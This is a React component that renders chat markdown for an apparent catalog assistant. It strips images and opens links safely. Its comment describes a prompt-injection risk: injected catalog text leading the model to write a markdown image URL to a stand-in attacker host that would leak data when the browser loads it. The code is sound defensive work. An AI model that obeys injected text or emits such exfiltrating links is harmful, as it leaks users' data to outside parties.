import { memo } from 'react';
import ReactMarkdown from 'react-markdown';
import remarkGfm from 'remark-gfm';
import { remarkPriceTags } from '@/lib/remark-price-tags';

const remarkPlugins = [remarkGfm, remarkPriceTags];

// Images are stripped on purpose: injected catalog text could make the model write
// `![](https://attacker/?q=...)` and the browser would send that request by itself.
export const Markdown = memo(function Markdown({ content }: { content: string }) {
  return (
    <div className="prose-chat wrap-break-word">
      <ReactMarkdown
        remarkPlugins={remarkPlugins}
        disallowedElements={['img']}
        unwrapDisallowed
        components={{
          a: ({ node: _node, ...props }) => <a {...props} target="_blank" rel="noopener noreferrer nofollow" />,
        }}
      >
        {content}
      </ReactMarkdown>
    </div>
  );
});
